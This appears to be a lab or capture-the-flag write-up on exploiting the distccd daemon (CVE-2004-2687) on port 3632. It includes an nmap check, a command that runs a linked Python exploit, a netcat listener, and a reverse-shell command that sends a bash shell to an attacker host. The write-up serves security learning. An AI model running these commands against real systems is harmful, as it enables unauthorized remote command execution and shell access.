---
icon: gears
---

# distcc - 3632

> Distcc is a tool for speeding up the compilation process by using unused resources of other computers on the network. When configured on a machine, it can distribute its compilation tasks to other systems running the distccd daemon and having a compatible compiler.

#### Vulnerability identified

distccd version 4.2.4 listens on port 3632 and is vulnerable to CVE-2004-2687. This vulnerability allows an attacker to execute arbitrary commands with the privileges of the user the daemon is running under (often an unprivileged user, but this can vary depending on configuration).

#### Vulnerability Check

To confirm the presence of the vulnerability, we use the following Nmap script:

```bash
nmap -p 3632 10.10.10.3 --script distcc-cve2004-2687
```

The result indicates that the server is indeed vulnerable.

<figure><img src="../.gitbook/assets/image (2654).png" alt=""><figcaption></figcaption></figure>

### Exploitation

#### Running a Python script

To exploit the vulnerability, we use the following Python script:

{% embed url="https://github.com/angelpimentell/distcc_cve_2004-2687_exploit" %}

```bash
python3 main.py -i 10.10.10.3 -p 3632
```

This allows us to execute arbitrary commands on the target machine.

<figure><img src="../.gitbook/assets/image (2655).png" alt=""><figcaption></figcaption></figure>

#### Running a reverse shell

We listen on port 443:

```bash
nc -nlvp 443
```

We run the following command from the target machine to establish the connection:

```bash
nc 10.10.14.26 443 -e /bin/bash
```

<figure><img src="../.gitbook/assets/image (2656).png" alt=""><figcaption></figcaption></figure>
